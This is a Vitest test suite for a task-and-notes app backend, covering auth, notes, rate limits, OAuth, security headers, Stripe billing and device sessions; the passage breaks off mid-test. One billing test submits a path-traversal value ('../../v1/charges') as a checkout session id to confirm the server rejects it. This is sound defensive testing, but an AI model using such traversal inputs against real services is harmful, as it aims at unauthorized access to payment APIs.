/* @vitest-environment node */
import { existsSync, mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { validateHeaderValue } from "node:http";
import { Readable } from "node:stream";
import { gunzipSync } from "node:zlib";
import { DatabaseSync } from "node:sqlite";
import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, it, vi } from "vitest";
import { createHash, randomBytes } from "node:crypto";
import { mkdirSync, readFileSync, utimesSync, writeFileSync } from "node:fs";
import { closeDatabase, createDatabase } from "./db.js";
import { readZip } from "./test-support/readZip.js";
import { createRequestHandler } from "./server.js";
import { resetRateLimits } from "./ai/rate-limit.js";
import { purgeExpiredAiRecords } from "./ai/grants.js";
import { allTools } from "./ai/tools.js";
import { changeEnd, newSchedule } from "./lib/schedule.js";
import { createRequestHandler as makeHandler } from "./server.js";
import { getRequestIpAddress } from "./auth.js";
import { inlineScriptHashes, policyFor } from "./security-headers.js";
import { deviceLabel } from "./sessions.js";
import { grantPlus, revokePlus } from "./plans.js";
import { createHash as hashOf, createHmac } from "node:crypto";

/** A Stripe-style v1 signature. */
const createHmacFor = (secret, payload) => createHmac("sha256", secret).update(payload).digest("hex");

let tempDir = "";
let db;
let handler;
/** @type {any} */
let config;

function createMockRequest({ method = "GET", url = "/", headers = {}, body }) {
  const payload =
    body == null ? [] : [Buffer.isBuffer(body) ? body : Buffer.from(typeof body === "string" ? body : JSON.stringify(body))];
  const request = /** @type {any} */ (Readable.from(payload));
  request.method = method;
  request.url = url;
  request.headers = Object.fromEntries(
    Object.entries(headers).map(([key, value]) => [key.toLowerCase(), value])
  );
  request.socket = { remoteAddress: "127.0.0.1" };
  return request;
}

function createMockResponse() {
  /** @type {Record<string, string | string[]>} */
  const headers = {};

  let statusCode = 200;
  let body = "";
  let ended = false;
  /** @type {Buffer[]} */
  const chunks = [];

  let resolveDone;
  const done = new Promise((resolve) => {
    resolveDone = resolve;
  });

  return {
    setHeader(name, value) {
      headers[name] = value;
    },
    writeHead(code, head = {}) {
      statusCode = code;
      Object.assign(headers, head);
    },
    // Streaming responses (the export ZIP) write chunks before end().
    write(chunk) {
      chunks.push(Buffer.from(chunk));
      return true;
    },
    on() {},
    once() {},
    // Attachment bytes arrive via stream.pipe(), which announces itself.
    emit() {
      return false;
    },
    destroyed: false,
    get writableEnded() {
      return ended;
    },
    destroy(error) {
      ended = true;
      this.destroyed = true;
      resolveDone(error);
    },
    end(chunk = "") {
      if (ended) return;
      ended = true;
      if (chunk && chunk.length) chunks.push(Buffer.from(chunk));
      body += typeof chunk === "string" ? chunk : Buffer.from(chunk).toString("utf8");
      resolveDone();
    },
    async asBuffer() {
      await done;
      return { statusCode, headers, body: Buffer.concat(chunks) };
    },
    async asJson() {
      await done;
      return {
        statusCode,
        headers,
        body: body ? JSON.parse(body) : null,
      };
    },
  };
}

async function invokeRaw(path, init = {}) {
  const request = createMockRequest({ method: init.method || "GET", url: path, headers: init.headers || {}, body: undefined });
  const response = createMockResponse();
  // A real response knows the request it answers.
  /** @type {any} */ (response).req = request;
  await handler(request, response);
  return response.asBuffer();
}

async function invoke(path, init = {}) {
  const request = createMockRequest({
    method: init.method || "GET",
    url: path,
    headers: init.headers || {},
    body: init.body,
  });
  const response = createMockResponse();
  /** @type {any} */ (response).req = request;
  await handler(request, response);
  return response.asJson();
}

/**
 * Signs in (making the account if it's new). Test accounts have Plus, as
 * everyone had when it launched, unless the test is about Basic.
 * @param {string} email
 * @param {{ basic?: boolean }} [opts]
 */
async function login(email, { basic = false } = {}) {
  const result = await invoke("/api/apps/test-app/auth/login", {
    method: "POST",
    headers: {
      "Content-Type": "application/json",
    },
    body: {
      email,
      password: "whatever",
    },
  });

  expect(result.statusCode).toBe(200);
  expect(result.body.access_token).toBeTruthy();
  if (!basic) grantPlus(db, { appId: "test-app", userId: result.body.user.id, source: "gift" });
  return result.body.access_token;
}

beforeAll(() => {
  tempDir = mkdtempSync(join(tmpdir(), "taskflow-backend-"));
  config = {
    host: "127.0.0.1",
    port: 0,
    appId: "test-app",
    appName: "Taskflow Test",
    publicAppUrl: "http://127.0.0.1:4173",
    dbFile: join(tempDir, "taskflow.sqlite"),
    // Empty until "the built app" below puts a page in it; never the real dist/.
    distRoot: join(tempDir, "dist"),
    sessionCookieName: "taskflow_test_session",
    sessionTtlDays: 30,
    deletedTaskRetentionDays: 7,
    allowAnyPassword: true,
    googleClientId: "",
    googleClientSecret: "",
    hasGoogleCredentials: false,
    googleMode: "disabled",
    googleCalendarClientId: "",
    googleCalendarClientSecret: "",
    hasGoogleCalendarCredentials: false,
    integrationsEnabled: false,
    syncIntervalMs: 300000,
    notificationPollMs: 60000,
    vapidPublicKey: "",
    vapidPrivateKey: "",
    vapidSubject: "mailto:test@example.com",
  };

  db = createDatabase(config);
  handler = createRequestHandler(config, db);
});

// Sign-ins are rate limited per address, and every test signs in from the
// same one.
beforeEach(() => resetRateLimits());

afterAll(() => {
  closeDatabase();
  rmSync(tempDir, { recursive: true, force: true });
});

describe("taskflow backend contract", () => {
  it("serves public settings", async () => {
    const result = await invoke("/api/apps/public/prod/public-settings/by-id/test-app");
    expect(result.statusCode).toBe(200);
    expect(result.body.app_id).toBe("test-app");
    expect(result.body.name).toBe("Taskflow Test");
    // The Terms and Privacy pages show it; none is configured here.
    expect(result.body.support_email).toBe("");
  });

  it("supports login, me, logout, and seeded priorities", async () => {
    const accessToken = await login("isaac@example.com");

    const meResult = await invoke("/api/apps/test-app/entities/User/me", {
      headers: {
        Authorization: `Bearer ${accessToken}`,
      },
    });

    expect(meResult.statusCode).toBe(200);
    expect(meResult.body.email).toBe("isaac@example.com");
    expect(meResult.body.role).toBe("admin");

    const prioritiesResult = await invoke("/api/apps/test-app/entities/Priority?sort=order", {
      headers: {
        Authorization: `Bearer ${accessToken}`,
      },
    });

    expect(prioritiesResult.statusCode).toBe(200);
    expect(prioritiesResult.body).toHaveLength(4);
    expect(prioritiesResult.body.map((p) => p.name)).toEqual([
      "Urgent",
      "High",
      "Normal",
      "Low",
    ]);

    const logoutResult = await invoke("/api/apps/auth/logout", {
      headers: {
        Authorization: `Bearer ${accessToken}`,
      },
    });

    expect(logoutResult.statusCode).toBe(200);

    const postLogoutMe = await invoke("/api/apps/test-app/entities/User/me", {
      headers: {
        Authorization: `Bearer ${accessToken}`,
      },
    });

    expect(postLogoutMe.statusCode).toBe(401);
  });

  it("supports notification settings and subscription endpoints", async () => {
    const accessToken = await login("notify@example.com");
    const headers = {
      Authorization: `Bearer ${accessToken}`,
      "Content-Type": "application/json",
    };

    const defaults = await invoke("/api/apps/test-app/notifications/settings", { headers });
    expect(defaults.statusCode).toBe(200);
    expect(defaults.body.available).toBe(false);
    expect(defaults.body.settings).toMatchObject({
      enabled: false,
      timedOffsetMinutes: 0,
      allDayTime: "9:00AM",
    });

    const saved = await invoke("/api/apps/test-app/notifications/settings", {
      method: "PUT",
      headers,
      body: {
        settings: {
          enabled: true,
          timeZone: "America/New_York",
          timedOffsetMinutes: -15,
          allDayTime: "8:30AM",
          includeExternalEvents: true,
        },
      },
    });
    expect(saved.statusCode).toBe(200);
    expect(saved.body.settings).toMatchObject({
      enabled: true,
      timeZone: "America/New_York",
      timedOffsetMinutes: -15,
      allDayTime: "8:30AM",
      includeExternalEvents: true,
    });

    const subscribed = await invoke("/api/apps/test-app/notifications/subscribe", {
      method: "POST",
      headers,
      body: {
        subscription: {
          endpoint: "https://push.example.com/notify-endpoint",
          keys: { p256dh: "p256dh", auth: "auth" },
        },
      },
    });
    expect(subscribed.statusCode).toBe(200);
    expect(subscribed.body.success).toBe(true);

    const unsubscribed = await invoke("/api/apps/test-app/notifications/unsubscribe", {
      method: "POST",
      headers,
      body: { endpoint: "https://push.example.com/notify-endpoint" },
    });
    expect(unsubscribed.statusCode).toBe(200);
    expect(unsubscribed.body.success).toBe(true);

    const test = await invoke("/api/apps/test-app/notifications/test", {
      method: "POST",
      headers,
    });
    expect(test.statusCode).toBe(503);
    expect(test.body.code).toBe("notifications_unavailable");
  });

  it("supports scoped CRUD for tasks and deleted-task retention", async () => {
    const isaacToken = await login("isaac@example.com");

    const createdTask = await invoke("/api/apps/test-app/entities/Task", {
      method: "POST",
      headers: {
        Authorization: `Bearer ${isaacToken}`,
        "Content-Type": "application/json",
      },
      body: {
        title: "Write backend",
        task_type: "recurring",
        recurrence: "weekly",
        recurrence_days: [1, 3],
        tags: ["backend", "important"],
        due_date: "2026-04-01",
      },
    });

    expect(createdTask.statusCode).toBe(201);
    expect(createdTask.body.title).toBe("Write backend");
    expect(createdTask.body.tags).toEqual(["backend", "important"]);
    expect(createdTask.body.recurrence_days).toEqual([1, 3]);

    const updatedTask = await invoke(`/api/apps/test-app/entities/Task/${createdTask.body.id}`, {
      method: "PUT",
      headers: {
        Authorization: `Bearer ${isaacToken}`,
        "Content-Type": "application/json",
      },
      body: {
        status: "done",
        completed_at: "2026-04-01T10:00:00.000Z",
      },
    });

    expect(updatedTask.statusCode).toBe(200);
    expect(updatedTask.body.status).toBe("done");

    const deletedRecord = await invoke("/api/apps/test-app/entities/DeletedTask", {
      method: "POST",
      headers: {
        Authorization: `Bearer ${isaacToken}`,
        "Content-Type": "application/json",
      },
      body: {
        task_id: createdTask.body.id,
        title: createdTask.body.title,
        task_type: "recurring",
        recurrence: "weekly",
        recurrence_days: [1, 3],
        tags: ["backend", "important"],
        deleted_at: "2026-04-01T10:30:00.000Z",
        subtasks: [],
      },
    });

    expect(deletedRecord.statusCode).toBe(201);
    expect(deletedRecord.body.expires_at).toBeTruthy();

    const isaacTasks = await invoke("/api/apps/test-app/entities/Task?sort=-created_date", {
      headers: {
        Authorization: `Bearer ${isaacToken}`,
      },
    });

    expect(isaacTasks.statusCode).toBe(200);
    expect(isaacTasks.body).toHaveLength(1);

    const otherUserToken = await login("other@example.com");
    const otherUserTasks = await invoke("/api/apps/test-app/entities/Task", {
      headers: {
        Authorization: `Bearer ${otherUserToken}`,
      },
    });

    expect(otherUserTasks.statusCode).toBe(200);
    expect(otherUserTasks.body).toHaveLength(0);

    const deleteTaskResult = await invoke(`/api/apps/test-app/entities/Task/${createdTask.body.id}`, {
      method: "DELETE",
      headers: {
        Authorization: `Bearer ${isaacToken}`,
      },
    });

    expect(deleteTaskResult.statusCode).toBe(200);
    expect(deleteTaskResult.body.success).toBe(true);
  });
});

describe("registry entities: Note", () => {
  it("supports full Note CRUD with per-user isolation", async () => {
    const isaacToken = await login("isaac@example.com");
    const auth = { Authorization: `Bearer ${isaacToken}` };

    // Untitled notes are allowed (client renders "Untitled").
    const created = await invoke("/api/apps/test-app/entities/Note", {
      method: "POST",
      headers: { ...auth, "Content-Type": "application/json" },
      body: { title: "", content_json: "", content_text: "", pinned: false },
    });
    expect(created.statusCode).toBe(201);
    expect(created.body.id).toMatch(/^note_/);
    expect(created.body.pinned).toBe(false);

    const updated = await invoke(`/api/apps/test-app/entities/Note/${created.body.id}`, {
      method: "PUT",
      headers: { ...auth, "Content-Type": "application/json" },
      body: { title: "Meeting notes", content_text: "agenda", pinned: true, tags: ["work", "q3"], priority_id: "priority_1" },
    });
    expect(updated.statusCode).toBe(200);
    expect(updated.body.title).toBe("Meeting notes");
    expect(updated.body.pinned).toBe(true);
    // Notes share tags + priority with tasks (JSON tags round-trip).
    expect(updated.body.tags).toEqual(["work", "q3"]);
    expect(updated.body.priority_id).toBe("priority_1");

    const listed = await invoke("/api/apps/test-app/entities/Note?sort=-updated_date", {
      headers: auth,
    });
    expect(listed.statusCode).toBe(200);
    expect(listed.body.some((n) => n.id === created.body.id)).toBe(true);

    // Another user must not see Isaac's notes.
    const otherToken = await login("someone-else@example.com");
    const otherList = await invoke("/api/apps/test-app/entities/Note", {
      headers: { Authorization: `Bearer ${otherToken}` },
    });
    expect(otherList.statusCode).toBe(200);
    expect(otherList.body.some((n) => n.id === created.body.id)).toBe(false);

    const deleted = await invoke(`/api/apps/test-app/entities/Note/${created.body.id}`, {
      method: "DELETE",
      headers: auth,
    });
    expect(deleted.statusCode).toBe(200);
  });
});

describe("account safety", () => {
  it("limits sign-in attempts from one address", async () => {
    const attempt = () => invoke("/api/apps/test-app/auth/login", { method: "POST", headers: { "Content-Type": "application/json" }, body: { email: "limit@example.com", password: "x" } });
    for (let i = 0; i < 20; i += 1) expect((await attempt()).statusCode).toBe(200);
    const refused = await attempt();
    expect(refused.statusCode).toBe(429);
    expect(refused.body.code).toBe("too_many_attempts");
  });

  it("takes the visitor's address from Cloudflare, never from X-Forwarded-For", () => {
    const request = (headers) => ({ headers, socket: { remoteAddress: "10.0.0.5" } });
    expect(getRequestIpAddress(request({ "cf-connecting-ip": "203.0.113.9", "x-forwarded-for": "1.2.3.4" }))).toBe("203.0.113.9");
    expect(getRequestIpAddress(request({ "x-forwarded-for": "1.2.3.4" }))).toBe("10.0.0.5");
  });

  it("ignores the any-password switch anywhere but this machine", async () => {
    const saved = handler;
    handler = makeHandler({ ...config, publicAppUrl: "https://zephyrly.app" }, db);
    try {
      const attempt = await invoke("/api/apps/test-app/auth/login", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: { email: "stranger@example.com", password: "anything" },
      });
      expect(attempt.statusCode).toBe(401);
      const settings = await invoke("/api/apps/public/prod/public-settings/by-id/test-app");
      expect(settings.body.auth_providers.email_password).toBe(false);
      expect(db.prepare("SELECT COUNT(*) AS n FROM users WHERE email = ?").get("stranger@example.com").n).toBe(0);
    } finally {
      handler = saved;
    }
  });

  it("Google sign-in needs an email Google has confirmed, and never moves an account to another Google account", async () => {
    const saved = handler;
    handler = makeHandler({ ...config, googleMode: "oauth", googleClientId: "id", googleClientSecret: "secret", hasGoogleCredentials: true }, db);
    let profile = {};
    const fetchSpy = /** @type {any} */ (vi.spyOn(globalThis, "fetch")).mockImplementation(async (/** @type {any} */ url) =>
      String(url).includes("oauth2.googleapis.com/token")
        ? new Response(JSON.stringify({ access_token: "google-access" }), { status: 200 })
        : new Response(JSON.stringify(profile), { status: 200 })
    );
    const signIn = async (info) => {
      profile = info;
      const start = await invoke("/api/apps/auth/login?app_id=test-app", { headers: { Accept: "application/json" } });
      const state = new URL(start.body.redirect_url).searchParams.get("state");
      return invoke(`/api/apps/auth/google/callback?state=${state}&code=abc`);
    };
    try {
      const unverified = await signIn({ sub: "g-1", email: "gina@example.com", email_verified: false, name: "Gina" });
      expect(unverified.statusCode).toBe(302);
      expect(new URL(String(unverified.headers.Location)).searchParams.get("auth_error")).toBe("google_email_unverified");
      expect(unverified.headers["Set-Cookie"]).toBeUndefined();
      expect(db.prepare("SELECT COUNT(*) AS n FROM users WHERE email = ?").get("gina@example.com").n).toBe(0);

      const ok = await signIn({ sub: "g-1", email: "gina@example.com", email_verified: true, name: "Gina" });
      expect(ok.statusCode).toBe(302);
      expect(String(ok.headers["Set-Cookie"])).toContain("taskflow_test_session=");

      // Someone else's Google account claiming the same email: refused.
      const other = await signIn({ sub: "g-2", email: "gina@example.com", email_verified: true, name: "Not Gina" });
      expect(new URL(String(other.headers.Location)).searchParams.get("auth_error")).toBe("google_account_mismatch");
      expect(other.headers["Set-Cookie"]).toBeUndefined();
      expect(db.prepare("SELECT google_subject FROM users WHERE email = ?").get("gina@example.com").google_subject).toBe("g-1");

      // Google's own error text never reaches the browser.
      fetchSpy.mockImplementationOnce(async () => new Response("secret internal detail", { status: 400 }));
      const failed = await signIn({});
      expect(new URL(String(failed.headers.Location)).searchParams.get("auth_error")).toBe("google_sign_in_failed");
      expect(failed.headers.Location).not.toContain("secret");
    } finally {
      fetchSpy.mockRestore();
      handler = saved;
    }
  });

  it("sends browser protections with every response, and a script policy for the page", async () => {
    const health = await invoke("/api/health");
    expect(health.headers).toMatchObject({
      "X-Content-Type-Options": "nosniff",
      "Referrer-Policy": "strict-origin-when-cross-origin",
      "Cross-Origin-Opener-Policy": "same-origin",
    });
    // HSTS only over HTTPS.
    expect(health.headers["Strict-Transport-Security"]).toBeUndefined();
    const saved = handler;
    handler = makeHandler({ ...config, publicAppUrl: "https://zephyrly.app" }, db);
    try {
      expect((await invoke("/api/health")).headers["Strict-Transport-Security"]).toBe("max-age=31536000");
    } finally {
      handler = saved;
    }

    // The page's one inline script (dark mode before load) is allowed by its exact hash, and no other inline script is.
    const html = readFileSync(new URL("../index.html", import.meta.url), "utf8");
    const inline = /<script>([\s\S]*?)<\/script>/.exec(html)[1];
    const policy = policyFor(html);
    expect(policy).toContain(`script-src 'self' 'sha256-${hashOf("sha256").update(inline).digest("base64")}'`);
    expect(policy).not.toMatch(/script-src[^;]*unsafe-inline/);
    expect(policy).toContain("frame-ancestors 'none'");
    expect(policy).toContain("object-src 'none'");
    expect(inlineScriptHashes('<script src="/a.js"></script><script>x()</script>')).toHaveLength(1);
  });
});

describe("Zephyrly Plus", () => {
  const api = (token) => async (method, path, body) =>
    invoke(`/api/apps/test-app${path}`, { method, headers: { Authorization: `Bearer ${token}`, "Content-Type": "application/json" }, body });
  const scheduleOn = JSON.stringify(newSchedule());

  it("Basic: the whole app, but not calendar sync or AI apps, and one schedule at a time", async () => {
    const basic = api(await login("basic@example.com", { basic: true }));
    const status = await basic("GET", "/billing");
    expect(status.body).toMatchObject({
      plan: "basic",
      limits: { storage_bytes: 500_000_000, active_schedules: 1, calendar_sync: false, ai_apps: false },
    });

    const refusal = (result, feature) => {
      expect(result.statusCode).toBe(402);
      expect(result.body).toMatchObject({ code: "plus_required", feature });
    };
    refusal(await basic("POST", "/ai/tokens", { label: "Claude", can_write: false, time_zone: "UTC" }), "aiApps");
    refusal(await basic("GET", "/integrations/google/connect"), "calendarSync");
    refusal(await basic("POST", "/integrations/apple/connect", { email: "a@icloud.com", password: "x" }), "calendarSync");

    // One schedule on at a time: a second is refused until the first is off.
    const first = (await basic("POST", "/entities/Note", { title: "Mon" })).body;
    const second = (await basic("POST", "/entities/Note", { title: "Tue" })).body;
    expect((await basic("PUT", `/entities/Note/${first.id}`, { schedule_json: scheduleOn })).statusCode).toBe(200);
    // Editing the one that's on is fine.
    expect((await basic("PUT", `/entities/Note/${first.id}`, { schedule_json: scheduleOn, title: "Monday" })).statusCode).toBe(200);
    refusal(await basic("PUT", `/entities/Note/${second.id}`, { schedule_json: scheduleOn }), "activeSchedules");
    const off = JSON.stringify({ ...JSON.parse(scheduleOn), enabled: false });
    expect((await basic("PUT", `/entities/Note/${first.id}`, { schedule_json: off })).statusCode).toBe(200);
    expect((await basic("PUT", `/entities/Note/${second.id}`, { schedule_json: scheduleOn })).statusCode).toBe(200);

    // A note brought back (Recently Deleted, Undo) keeps its schedule, switched off.
    const restored = (await basic("POST", "/entities/Note", { title: "Wed", schedule_json: scheduleOn })).body;
    expect(JSON.parse(restored.schedule_json).enabled).toBe(false);
  });

  it("Plus: all of it, and a refund takes it away again", async () => {
    const token = await login("plus@example.com");
    const plus = api(token);
    expect((await plus("GET", "/billing")).body).toMatchObject({ plan: "plus", source: "gift", limits: { active_schedules: null, calendar_sync: true, ai_apps: true } });
    const made = await plus("POST", "/ai/tokens", { label: "Claude", can_write: false, time_zone: "UTC" });
    expect(made.statusCode).toBe(201);
    const notes = await Promise.all(["A", "B"].map(async (title) => (await plus("POST", "/entities/Note", { title })).body));
    for (const n of notes) expect((await plus("PUT", `/entities/Note/${n.id}`, { schedule_json: scheduleOn })).statusCode).toBe(200);

    const me = (await plus("GET", "/entities/User/me")).body;
    revokePlus(db, { appId: "test-app", userId: me.id, reason: "refund" });
    expect((await plus("GET", "/billing")).body.plan).toBe("basic");
    // The AI connection stays listed but stops working.
    const mcp = await invoke("/api/mcp", {
      method: "POST",
      headers: { Authorization: `Bearer ${made.body.token}`, "Content-Type": "application/json" },
      body: { jsonrpc: "2.0", id: 1, method: "tools/list" },
    });
    expect(mcp.statusCode).toBe(401);
  });

  describe("buying it", () => {
    const stripeConfig = { stripeSecretKey: "rk_test_x", stripeWebhookSecret: "whsec_route", stripePriceId: "price_plus" };
    let saved;
    let stripeCalls;
    beforeEach(async () => {
      const { resetBillingCache } = await import("./billing.js");
      resetBillingCache();
      saved = handler;
      handler = makeHandler({ ...config, ...stripeConfig }, db);
      stripeCalls = [];
      vi.spyOn(globalThis, "fetch").mockImplementation(async (url, init = {}) => {
        stripeCalls.push({ url: String(url), method: init.method, body: String(init.body || "") });
        const u = String(url);
        if (u.includes("/prices/price_plus")) return new Response(JSON.stringify({ id: "price_plus", unit_amount: 900, currency: "usd" }), { status: 200 });
        if (u.endsWith("/checkout/sessions") && init.method === "POST") return new Response(JSON.stringify({ id: "cs_test_new1234567890", url: "https://checkout.stripe.com/c/pay/cs_test_new1234567890" }), { status: 200 });
        const session = /\/checkout\/sessions\/(cs_test_\w+)/.exec(u);
        if (session) return new Response(JSON.stringify(stripeSessions[session[1]] || {}), { status: session[1] in stripeSessions ? 200 : 404 });
        return new Response("{}", { status: 404 });
      });
    });
    afterEach(() => {
      vi.restoreAllMocks();
      handler = saved;
    });
    /** Sessions as Stripe would have them. */
    const stripeSessions = {};
    const paid = (id, userId) => ({
      id, mode: "payment", payment_status: "paid", client_reference_id: userId, metadata: { app_id: "test-app" },
      payment_intent: `pi_${id}`, amount_total: 900, currency: "usd", line_items: { data: [{ price: { id: "price_plus" }, quantity: 1 }] },
    });

    it("Checkout is for this account at the server's price, whatever the app sends", async () => {
      const token = await login("buyer@example.com", { basic: true });
      const buyer = api(token);
      expect((await buyer("GET", "/billing")).body.buy).toEqual({ available: true, price: { amount: 900, currency: "usd", label: "$9", tax_added: false } });
      const started = await buyer("POST", "/billing/checkout", { price: "price_free", amount: 1, client_reference_id: "someone_else" });
      expect(started.statusCode).toBe(200);
      expect(started.body.url).toBe("https://checkout.stripe.com/c/pay/cs_test_new1234567890");
      const sent = new URLSearchParams(stripeCalls.find((c) => c.method === "POST").body);
      const me = (await buyer("GET", "/entities/User/me")).body;
      expect(sent.get("line_items[0][price]")).toBe("price_plus");
      expect(sent.get("line_items[0][quantity]")).toBe("1");
      expect(sent.get("client_reference_id")).toBe(me.id);
      expect(sent.get("mode")).toBe("payment");
      expect(sent.get("consent_collection[terms_of_service]")).toBe("required");
      expect(sent.get("custom_text[terms_of_service_acceptance][message]")).toContain("isn't refundable");
      expect(sent.get("custom_text[terms_of_service_acceptance][message]")).toContain("[Terms of Service](http://127.0.0.1:4173/terms)");
      expect(sent.get("success_url")).toBe("http://127.0.0.1:4173/Settings?plus=done&session_id={CHECKOUT_SESSION_ID}");
    });

    it("coming back grants Plus only if Stripe says this account paid", async () => {
      const buyerToken = await login("returning@example.com", { basic: true });
      const buyer = api(buyerToken);
      const me = (await buyer("GET", "/entities/User/me")).body;
      const someone = (await api(await login("someone@example.com", { basic: true }))("GET", "/entities/User/me")).body;
      stripeSessions.cs_test_theirs123456 = paid("cs_test_theirs123456", someone.id);
      stripeSessions.cs_test_unpaid123456 = { ...paid("cs_test_unpaid123456", me.id), payment_status: "unpaid" };
      stripeSessions.cs_test_mine12345678 = paid("cs_test_mine12345678", me.id);

      // Someone else's paid session, an unpaid one, a made-up id: nothing.
      for (const id of ["cs_test_theirs123456", "cs_test_unpaid123456"]) {
        expect((await buyer("POST", "/billing/confirm", { session_id: id })).body.plan).toBe("basic");
      }
      expect((await buyer("POST", "/billing/confirm", { session_id: "../../v1/charges" })).statusCode).toBe(400);
      expect((await buyer("POST", "/billing/confirm", { session_id: "cs_test_mine12345678" })).body).toMatchObject({ plan: "plus", source: "stripe" });
      // And the other person didn't get it from my link.
      expect((await api(await login("someone@example.com", { basic: true }))("GET", "/billing")).body.plan).toBe("basic");
      // Already Plus: no second checkout.
      expect((await buyer("POST", "/billing/checkout")).statusCode).toBe(409);
    });

    it("the webhook needs Stripe's signature, and each event counts once", async () => {
      const me = (await api(await login("hooked@example.com", { basic: true }))("GET", "/entities/User/me")).body;
      stripeSessions.cs_test_hook12345678 = paid("cs_test_hook12345678", me.id);
      const event = JSON.stringify({ id: "evt_route_1", type: "checkout.session.completed", data: { object: { id: "cs_test_hook12345678" } } });
      const hook = (body, signature) =>
        invoke("/api/billing/stripe/webhook", { method: "POST", headers: { "Content-Type": "application/json", ...(signature ? { "Stripe-Signature": signature } : {}) }, body });
      const t = Math.floor(Date.now() / 1000);
      const signed = `t=${t},v1=${createHmacFor("whsec_route", `${t}.${event}`)}`;

      expect((await hook(event)).statusCode).toBe(400);
      expect((await hook(event, `t=${t},v1=${createHmacFor("whsec_guess", `${t}.${event}`)}`)).statusCode).toBe(400);
      expect(db.prepare("SELECT COUNT(*) AS n FROM entitlements WHERE user_id = ?").get(me.id).n).toBe(0);

      expect((await hook(event, signed)).statusCode).toBe(200);
      expect((await hook(event, signed)).statusCode).toBe(200);
      expect(db.prepare("SELECT COUNT(*) AS n FROM entitlements WHERE user_id = ? AND revoked_at IS NULL").get(me.id).n).toBe(1);
    });

    it("with Stripe not set up, buying is off and says so", async () => {
      handler = saved;
      const basic = api(await login("nostripe@example.com", { basic: true }));
      expect((await basic("GET", "/billing")).body.buy).toEqual({ available: false, price: null });
      expect((await basic("POST", "/billing/checkout")).statusCode).toBe(503);
      expect((await invoke("/api/billing/stripe/webhook", { method: "POST", body: "{}" })).statusCode).toBe(503);
    });
  });

  it("everyone already here when Plus launched gets it once, as a founding member; later sign-ups start on Basic", () => {
    const dir = mkdtempSync(join(tmpdir(), "taskflow-founding-"));
    const cfg = { ...config, dbFile: join(dir, "t.sqlite") };
    try {
      // A database from before Plus: accounts, and no launch yet.
      let fresh = createDatabase(cfg);
      const addUser = (id) =>
        fresh
          .prepare(`INSERT INTO users (id, app_id, full_name, email, role, auth_provider, preferences_json, created_date, updated_date) VALUES (?, 'test-app', '', ?, 'user', 'google', '{}', ?, ?)`)
          .run(id, `${id}@example.com`, new Date().toISOString(), new Date().toISOString());
      addUser("user_early_1");
      addUser("user_early_2");
      fresh.prepare(`DELETE FROM app_flags WHERE name = 'plus_founding_members'`).run();
      fresh.close();

      fresh = createDatabase(cfg); // the first boot with Plus
      addUser("user_late");
      fresh.close();
      fresh = createDatabase(cfg); // and a later one
      const rows = fresh.prepare(`SELECT user_id, source FROM entitlements ORDER BY user_id`).all();
      expect(rows.map((r) => [r.user_id, r.source])).toEqual([
        ["user_early_1", "founding"],
        ["user_early_2", "founding"],
      ]);
      fresh.close();
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });
});

describe("signed-in devices", () => {
  it("lists where the account is signed in, and signs out one or everywhere else", async () => {
    const signIn = async (userAgent) => {
      const result = await invoke("/api/apps/test-app/auth/login", {
        method: "POST",
        headers: { "Content-Type": "application/json", "User-Agent": userAgent },
        body: { email: "devices@example.com", password: "x" },
      });
      return { Authorization: `Bearer ${result.body.access_token}` };
    };
    const phone = await signIn("Mozilla/5.0 (iPhone; CPU iPhone OS 18_0 like Mac OS X) AppleWebKit/605.1.15 Version/18.0 Mobile/15E148 Safari/604.1");
    const laptop = await signIn("Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/140.0 Safari/537.36");
    const tablet = await signIn("Mozilla/5.0 (iPad; CPU OS 18_0 like Mac OS X) AppleWebKit/605.1.15 Version/18.0 Safari/604.1");

    const listed = await invoke("/api/apps/test-app/sessions", { headers: laptop });
    expect(listed.statusCode).toBe(200);
    expect(listed.body.sessions.map((s) => [s.device, s.current]).sort()).toEqual([
      ["Chrome on Mac", true],
      ["Safari on iPad", false],
      ["Safari on iPhone", false],
    ]);

    // Signing out the iPad: its token stops working at once.
    const ipad = listed.body.sessions.find((s) => s.device === "Safari on iPad");
    expect((await invoke(`/api/apps/test-app/sessions/${ipad.id}`, { method: "DELETE", headers: laptop })).statusCode).toBe(200);
    expect((await invoke("/api/apps/test-app/entities/User/me", { headers: tablet })).statusCode).toBe(401);

    // This device isn't signed out from here, and nobody else's can be touched.
    const mine = listed.body.sessions.find((s) => s.current);
    expect((await invoke(`/api/apps/test-app/sessions/${mine.id}`, { method: "DELETE", headers: laptop })).statusCode).toBe(400);
    const stranger = { Authorization: `Bearer ${await login("stranger-devices@example.com")}` };
    expect((await invoke(`/api/apps/test-app/sessions/${mine.id}`, { method: "DELETE", headers: stranger })).statusCode).toBe(404);
    expect((await invoke("/api/apps/test-app/sessions", { headers: stranger })).body.sessions).toHaveLength(1);

    // Everywhere else: the phone is out, the laptop stays in.
    const others = await invoke("/api/apps/test-app/sessions/sign-out-others", { method: "POST", headers: laptop });
    expect(others.body.signed_out).toBe(1);
    expect((await invoke("/api/apps/test-app/entities/User/me", { headers: phone })).statusCode).toBe(401);
    expect((await invoke("/api/apps/test-app/entities/User/me", { headers: laptop })).statusCode).toBe(200);
    expect((await invoke("/api/apps/test-app/sessions", {})).statusCode).toBe(401);
  });

  it("names devices from their browser", () => {
    expect(deviceLabel("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/140.0 Safari/537.36 Edg/140.0")).toBe("Edge on Windows");
    expect(deviceLabel("Mozilla/5.0 (Linux; Android 15) AppleWebKit/537.36 Chrome/140.0 Mobile Safari/537.36")).toBe("Chrome on Android");
    expect(deviceLabel("Mozilla/5.0 (X11; Linux x86_64; rv:130.0) Gecko/20100101 Firefox/130.0")).toBe("Firefox on Linux");
    expect(deviceLabel("")).toBe("Unknown device");
  });
});

describe("a tag as an expedition", () => {
  it("is kept as it was sent, taken off again, and refused when it isn't one", async () => {
    const token = await login("expedition@example.com");
    const headers = { Authorization: `Bearer ${token}`, "Content-Type": "application/json" };
    const expedition = { v: 1, by: "2027-06-20", started: "2026-12-23", reached: "" };
    const put = (id, body) => invoke(`/api/apps/test-app/entities/SavedTag/${id}`, { method: "PUT", headers, body });
